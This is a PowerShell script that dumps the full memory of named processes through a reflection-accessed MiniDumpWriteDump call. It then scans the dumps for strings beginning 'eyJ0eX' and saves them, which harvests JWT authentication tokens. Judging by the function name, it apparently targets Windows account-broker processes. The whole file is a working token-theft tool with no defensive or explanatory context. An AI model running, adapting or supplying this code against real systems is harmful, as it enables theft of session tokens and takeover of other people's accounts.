function Out-WAMBAM
{
    param(
        [Parameter(Mandatory=$true)]
        $p,

        [Parameter(Mandatory=$true)]
        [string] $DumpFilePath
    )

    BEGIN
    {
        $WER = [PSObject].Assembly.GetType('System.Management.Automation.WindowsErrorReporting')
        $WERNativeMethods = $WER.GetNestedType('NativeMethods', 'NonPublic')
        $Flags = [Reflection.BindingFlags] 'NonPublic, Static'
        $MiniDumpWriteDump = $WERNativeMethods.GetMethod('MiniDumpWriteDump', $Flags)
        $MiniDumpWithFullMemory = [UInt32] 2
    }

    PROCESS
    {
        $Process = $p
        $ProcessId = $Process.Id
        $ProcessName = $Process.Name
        $ProcessHandle = $Process.Handle
        $ProcessFileName = "$($ProcessName)_$($ProcessId).dmp"

        $ProcessDumpPath = Join-Path $DumpFilePath $ProcessFileName

        $FileStream = New-Object IO.FileStream($ProcessDumpPath, [IO.FileMode]::Create)

        $Result = $MiniDumpWriteDump.Invoke($null, @(
            $ProcessHandle,
            $ProcessId,
            $FileStream.SafeFileHandle,
            $MiniDumpWithFullMemory,
            [IntPtr]::Zero,
            [IntPtr]::Zero,
            [IntPtr]::Zero
        ))

        $FileStream.Close()

        if (-not $Result)
        {
            $Exception = New-Object ComponentModel.Win32Exception
            $ExceptionMessage = "$($Exception.Message) ($($ProcessName):$($ProcessId))"
            Remove-Item $ProcessDumpPath -ErrorAction SilentlyContinue
            throw $ExceptionMessage
        }
        else
        {
            Get-ChildItem $ProcessDumpPath
        }
    }
}

function Invoke-Scrape {
    [CmdletBinding()]
    Param (
        [Parameter(Position = 0, Mandatory = $true)]
        [String] $Proc,
    
        [Parameter()]
        [String] $Outfile
    )

    $dest = $PWD.Path   # make sure it's a string path
    
    Write-Output "Starting Scraper"
    
    $Procs = Get-Process $Proc -ErrorAction SilentlyContinue
    if ($Procs) {
        Write-Output "Target process is running. Dumping memory..."
        foreach ($p in $Procs) {
            Out-WAMBAM -p $p -DumpFilePath $dest
        }
        $dumps = Get-ChildItem -Path $dest -Filter *.dmp | Select-Object -ExpandProperty FullName
        foreach ($d in $dumps) {
            Write-Output "Scraping memory dump: $d"
            Select-String -Path $d -Pattern 'eyJ0eX' | 
                ForEach-Object { $_.Line } | 
                Out-File -Append -Encoding ascii $Outfile
        }
    }
    else {
        Write-Output "Target process not running"
    }
}
